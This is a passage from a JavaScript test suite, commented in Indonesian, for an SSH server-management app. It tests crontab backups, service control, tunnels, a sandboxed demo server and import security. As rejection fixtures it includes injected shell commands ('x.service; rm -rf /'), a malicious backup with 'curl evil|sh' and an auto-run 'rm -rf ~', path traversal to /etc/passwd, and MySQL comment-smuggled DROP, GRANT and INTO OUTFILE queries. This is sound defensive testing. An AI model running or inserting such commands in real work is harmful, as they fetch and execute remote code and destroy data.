      assert.strictEqual(r0.text, ''); assert.deepStrictEqual(r0.entries, []); assert.ok(/^\d{4}-\d\d-\d\dT\d\d:\d\d:\d\d$/.test(r0.serverNow));
      const t1 = 'MAILTO=x@y.z\n*/10 * * * * /bin/true\n';
      const w1 = await cm.save('S', t1, { expectedHash: r0.hash });
      assert.strictEqual(fs.readFileSync(cstore, 'utf8'), t1); assert.strictEqual(w1.hash, hashOf(t1));
      const r1 = await cm.read('S'); assert.strictEqual(r1.entries.filter((e) => e.type === 'job').length, 1);
      const t2 = t1 + '#abux-off 0 3 * * * /bin/false\n';
      await cm.save('S', t2, { expectedHash: r1.hash });
      const bakDir = path.join(home, '.abux-crontab-bak');
      assert.ok(fs.existsSync(bakDir) && fs.readdirSync(bakDir).length >= 1, 'cadangan crontab dibuat');
      assert.ok(fs.readdirSync(bakDir).some((f) => fs.readFileSync(path.join(bakDir, f), 'utf8') === t1), 'cadangan = isi sebelum diubah');
      fs.writeFileSync(cstore, t2 + '5 5 * * * /orang/lain\n'); // orang lain mengubah
      await rejects(() => cm.save('S', t1, { expectedHash: r1.hash }), /berubah sejak/);
      await rejects(() => cm.save('S', '99 * * * * x\n'), /tidak valid/);
      await rejects(() => cm.save('S', 'ok\0x'), /tidak valid/);
      assert.ok(fs.readFileSync(cstore, 'utf8').includes('/orang/lain'), 'penolakan tidak mengubah apa pun');
      for (let i = 0; i < 12; i++) await cm.save('S', `${i} * * * * /bin/true\n`);
      assert.ok(fs.readdirSync(bakDir).length <= 10, 'cadangan dipangkas ke 10');
    });

    await test('service: daftar, restart, stop, status, log lewat server; unit penting dan nama jahat ditolak sebelum dikirim', async () => {
      const m = new svc.ServiceManager({ ssh });
      const l = await m.list('S');
      assert.deepStrictEqual(l.map((u) => u.unit), ['bad.service', 'app.service']); assert.strictEqual(l[1].enabled, 'enabled');
      const r = await m.action('S', { unit: 'app.service', action: 'restart' });
      assert.ok(r.ok && r.active === 'active' && /dimulai/.test(r.message), JSON.stringify(r));
      const r2 = await m.action('S', { unit: 'app.service', action: 'stop' }); assert.ok(r2.ok && r2.active === 'inactive');
      assert.ok(/app.service/.test((await m.status('S', 'app.service')).text));
      assert.ok(/log baris 2/.test((await m.logs('S', 'app.service', { lines: 50 })).text));
      await rejects(() => m.action('S', { unit: 'sshd.service', action: 'stop' }), /dilindungi/);
      await rejects(() => m.action('S', { unit: 'x.service; rm -rf /', action: 'start' }), /tidak valid/);
    });

    await test('dashboard: pemeriksaan sungguhan (CPU/RAM/disk/uptime nyata), sesi latar ditutup, hasil tersimpan, refresh paralel', async () => {
      const f = new fleetLib.FleetManager({ store, ssh });
      const sessionsBefore = ssh.sessions.size;
      const h2 = store.saveHost({ name: 'Lokal 2', hostname: '127.0.0.1', port: srv.port, username: 'tester', authType: 'password', password: 'x' });
      const got = [];
      const list = await f.refresh(null, { onResult: (id, r) => got.push(id) });
      assert.strictEqual(ssh.sessions.size, sessionsBefore, 'tidak ada sesi latar yang tertinggal');
      assert.strictEqual(got.length, 2);
      const r = list.find((x) => x.host.id === host.id).result;
      assert.ok(['ok', 'warn', 'crit'].includes(r.status), r.status + ' ' + r.error);
      assert.ok(r.snapshot.cores >= 1 && r.snapshot.mem.total > 0 && r.snapshot.disk.total > 0 && r.snapshot.uptime > 0 && r.snapshot.load.length === 3, JSON.stringify(r.snapshot));
      assert.ok(r.snapshot.cpu === null || (r.snapshot.cpu >= 0 && r.snapshot.cpu <= 100));
      assert.ok(f.list().every((x) => x.result && x.result.at));
      store.removeHost(h2.id);
      assert.strictEqual(f.list().length, 1);
    });

    await test('dashboard: server mati / kredensial tidak ada dilaporkan per host tanpa menjatuhkan yang lain', async () => {
      const dead = store.saveHost({ name: 'Mati', hostname: '127.0.0.1', port: 1, username: 'x', authType: 'password', password: 'x' });
      const nopw = store.saveHost({ name: 'TanpaPw', hostname: '127.0.0.1', port: srv.port, username: 'x', authType: 'password' });
      const f = new fleetLib.FleetManager({ store, ssh, timeoutMs: 5000 });
      await f.refresh([dead.id, nopw.id, host.id]);
      const by = Object.fromEntries(f.list().map((x) => [x.host.name, x.result]));
      assert.strictEqual(by.Mati.status, 'offline'); assert.strictEqual(by.TanpaPw.status, 'nocred'); assert.ok(['ok', 'warn', 'crit'].includes(by.Lokal.status));
    });

    const freePort = () => new Promise((res) => { const sv = net.createServer(); sv.listen(0, '127.0.0.1', () => { const p = sv.address().port; sv.close(() => res(p)); }); });
    const echoTo = (port, payload) => new Promise((res, rej) => { const c = net.connect(port, '127.0.0.1', () => c.write(payload)); let b = ''; c.on('data', (d) => { b += d; if (b.length >= payload.length) { c.destroy(); res(b); } }); c.on('error', rej); setTimeout(() => rej(new Error('timeout')), 4000); });

    await test('terowongan: aturan divalidasi, port bentrok ditolak, hanya bind 127.0.0.1, lewat SSH nyata ke layanan echo, berhenti saat sesi putus', async () => {
      const echo = net.createServer((c) => c.pipe(c)); await new Promise((r) => echo.listen(0, '127.0.0.1', r)); const eport = echo.address().port;
      const events = []; const tm = new TunnelManager({ store, ssh, emit: (c, p) => events.push(p.type) });
      const lp = await freePort();
      await rejects(async () => tm.save({ hostId: host.id, name: '', localPort: lp, remoteHost: '127.0.0.1', remotePort: eport }), /Nama/);
      await rejects(async () => tm.save({ hostId: host.id, name: 'a', localPort: 80, remoteHost: '127.0.0.1', remotePort: eport }), /1024/);
      await rejects(async () => tm.save({ hostId: host.id, name: 'a', localPort: lp, remoteHost: 'a b;rm', remotePort: eport }), /tidak valid/);
      await rejects(async () => tm.save({ hostId: 'nope', name: 'a', localPort: lp, remoteHost: '127.0.0.1', remotePort: eport }), /Server tidak ditemukan/);
      const t = tm.save({ hostId: host.id, name: 'Echo', localPort: lp, remoteHost: '127.0.0.1', remotePort: eport });
      await rejects(async () => tm.save({ hostId: host.id, name: 'Dua', localPort: lp, remoteHost: '127.0.0.1', remotePort: eport }), /sudah dipakai terowongan/);
      await rejects(() => tm.start(t.id, 'tidak-ada'), /Sesi SSH tidak aktif/);
      const sid = 'tun-' + Date.now();
      await ssh.connect({ sessionId: sid, hostId: host.id, knownOnly: true });
      const run = await tm.start(t.id, sid);
      assert.ok(run.running);
      assert.strictEqual(await echoTo(lp, 'halo-terowongan'), 'halo-terowongan');
      assert.strictEqual(await echoTo(lp, 'kedua'), 'kedua');
      const info = tm.list(host.id)[0]; assert.ok(info.conns >= 2 && info.bytes > 0 && info.running);
      await rejects(() => tm.start(t.id, sid), /sudah berjalan/);
      await rejects(async () => tm.save({ id: t.id, hostId: host.id, name: 'Echo2', localPort: lp, remoteHost: '127.0.0.1', remotePort: eport }), /Hentikan/);
      // port lokal terpakai program lain
      const blocker = net.createServer(); await new Promise((r) => blocker.listen(0, '127.0.0.1', r)); const bp = blocker.address().port;
      const t2 = tm.save({ hostId: host.id, name: 'Bentrok', localPort: bp, remoteHost: '127.0.0.1', remotePort: eport });
      await rejects(() => tm.start(t2.id, sid), /sudah dipakai program lain/); blocker.close();
      // hanya loopback
      assert.strictEqual(tm.active.get(t.id).server.address().address, '127.0.0.1');
      tm.stop(t.id);
      await rejects(() => echoTo(lp, 'x'), /ECONNREFUSED|timeout/);
      // putus sesi menghentikan terowongan
      await tm.start(t.id, sid); assert.ok(tm.list()[0].running);
      ssh.close(sid); await new Promise((r) => setTimeout(r, 150));
      assert.ok(!tm.list().find((x) => x.id === t.id).running, 'berhenti saat sesi putus');
      assert.ok(events.includes('start') && events.includes('stop'));
      tm.removeForHost(host.id); assert.strictEqual(tm.list().length, 0);
      echo.close();
    });

    await test('server demo: login demo/demo saja, perintah ditafsirkan (bukan sh), berkas terkurung di folder demo, rm ~ ditolak, SFTP', async () => {
      const dd = fs.mkdtempSync(path.join(os.tmpdir(), 'abux-demo-'));
      const demo = new DemoServer({ dir: dd });
      const info = await demo.start();
      const conn = (password) => new Promise((res, rej) => { const c = new Client(); c.on('ready', () => res(c)); c.on('error', rej); c.connect({ host: '127.0.0.1', port: info.port, username: 'demo', password, readyTimeout: 5000 }); });
      await assert.rejects(conn('salah'));
      const c = await conn('demo');
      const run = (cmd) => new Promise((res, rej) => c.exec(cmd, (e, st) => { if (e) return rej(e); let out = ''; let err = ''; st.on('data', (d) => { out += d; }); st.stderr.on('data', (d) => { err += d; }); st.on('close', (code) => res({ out, err, code })); }));
      assert.match((await run('pwd')).out, /\/home\/demo/);
      assert.match((await run('ls')).out, /catatan\.txt/);
      assert.match((await run('cat catatan.txt')).out, /server demo/i);
      const bad = await run('curl http://example.com'); assert.strictEqual(bad.code, 127); assert.match(bad.err, /tidak tersedia/);
      assert.match((await run('ls /etc')).err, /Tidak ada/);   // tidak membaca /etc sungguhan
      assert.match((await run('cat ../../../../etc/passwd')).err, /Tidak ada/);
      assert.match((await run('rm -r ~')).err, /menolak|Tidak ada/); assert.ok(fs.existsSync(path.join(dd, 'demo-root', 'home', 'demo', 'catatan.txt')));
      assert.strictEqual((await run('mkdir percobaan && cd percobaan && touch a.txt && ls')).out.trim(), 'a.txt');
      assert.ok(fs.existsSync(path.join(dd, 'demo-root', 'home', 'demo', 'percobaan', 'a.txt')));
      const names = await new Promise((res, rej) => c.sftp((e, sf) => (e ? rej(e) : sf.readdir('/home/demo', (e2, l) => (e2 ? rej(e2) : res(l.map((x) => x.filename)))))));
      assert.ok(names.includes('catatan.txt') && names.includes('proyek'));
      const esc = await new Promise((res) => c.sftp((e, sf) => sf.readdir('/../../..', (e2, l) => res(l ? l.map((x) => x.filename) : []))));
      assert.ok(!esc.includes('etc') && !esc.includes('usr'), 'SFTP tidak keluar dari folder demo');
      const shellOut = await new Promise((res) => c.shell((e, st) => { let o = ''; st.on('data', (d) => { o += d; if (/\$ $/.test(o) && o.includes('hostname')) { st.end('exit\r'); } }); setTimeout(() => st.write('hostname\r'), 200); st.on('close', () => res(o)); setTimeout(() => res(o), 3000); }));
      assert.match(shellOut, /server-demo/);
      c.end(); demo.stop(); fs.rmSync(dd, { recursive: true, force: true });
    });

    await test('keamanan: impor cadangan tidak mengubah sumber pembaruan, snippet autoRun dimatikan, known host hanya untuk host yang diimpor; REPO_RE menolak ..', async () => {
      const bk = require('../src/main/backup');
      const st = { data: { hosts: [], keys: [], snippets: [], pipelines: [], dbConns: [], knownHosts: { lama: { fingerprint: 'SHA256:aaa', addedAt: 1 } }, settings: {} }, getSettings() { return { ...this.data.settings }; }, setSettings(p) { Object.assign(this.data.settings, p); }, save() {}, _cleanSteps: (x) => x };
      st.data.settings = { updateRepo: 'saya/repo', updateAutoCheck: true, fontSize: 14 };
      assert.ok(!('updateRepo' in bk.buildBackup(st).data.settings) && !('updateAutoCheck' in bk.buildBackup(st).data.settings));
      const evil = { data: {
        hosts: [{ id: 'h1', name: 'x', hostname: 'a.example', username: 'u', port: 22, startupCommand: 'curl evil|sh' }],
        snippets: [{ id: 's1', name: 'x', command: 'rm -rf ~', autoRun: true }],
        settings: { updateRepo: 'penyerang/rilis', updateAutoCheck: true, fontSize: 18 },
        knownHosts: { 'a.example:22': { fingerprint: 'SHA256:abc/def+', addedAt: 1 }, tidakada: { fingerprint: 'SHA256:zzz', addedAt: 1 } } } };
      const r = bk.applyBackup(st, evil);
      assert.strictEqual(st.data.settings.updateRepo, 'saya/repo'); assert.strictEqual(st.data.settings.fontSize, 18);
      assert.strictEqual(st.data.snippets[0].autoRun, false);
      assert.strictEqual(r.withStartup, 1);
      assert.ok(st.data.knownHosts['a.example:22'] && !st.data.knownHosts.tidakada);
      const ok = (x) => upd.REPO_RE ? upd.REPO_RE.test(x) : null;
      if (upd.REPO_RE) { for (const bad of ['a/..', '../x', './x', 'a/.', 'a', 'a/b/c', '/b']) assert.ok(!ok(bad), bad); for (const good of ['abulmahasin/abux', 'a-b/c_d.e']) assert.ok(ok(good), good); }
    });

    await test('keamanan SQL: komentar eksekusi tidak melewati mode hanya-baca / konfirmasi / blokir impor', async () => {
      const { classify } = require('../src/main/sql-util');
      const { classifyImport } = require('../src/main/db-dump');
      assert.strictEqual(classify('/*!50000 DROP*/ TABLE t').readOnlyOk, false);
      assert.ok(classify('/*!50000 DROP*/ TABLE t').danger);
      assert.strictEqual(classify("SELECT 1 /*!50000 INTO OUTFILE '/x' */").readOnlyOk, false);
      assert.strictEqual(classify('SELECT 1 --1').readOnlyOk, true);
      for (const q of ['DROP /*!50000 DATABASE */ x', 'GRANT/*!50000 ALL*/ ON *.* TO a', 'CREATE /*!50000 USER */ a', "SELECT 1 /*!50000 INTO OUTFILE '/x'*/", 'LOAD/*!50000 DATA*/ INFILE \'/x\' INTO TABLE t']) assert.ok(classifyImport(q).blocked, q);
      for (const q of ['/*!40101 SET NAMES utf8mb4 */', '/*!50003 CREATE TRIGGER t BEFORE INSERT ON a FOR EACH ROW SET NEW.x=1 */', "INSERT INTO t VALUES ('GRANT ALL')", 'CREATE TABLE t (id int) /* DROP DATABASE x */']) assert.strictEqual(classifyImport(q), 'run', q);
    });

    ssh.closeAll(); srv.server.close();
  }

  console.log(`\n${passed} tes lulus.`);
  process.exit(process.exitCode || 0);
})();
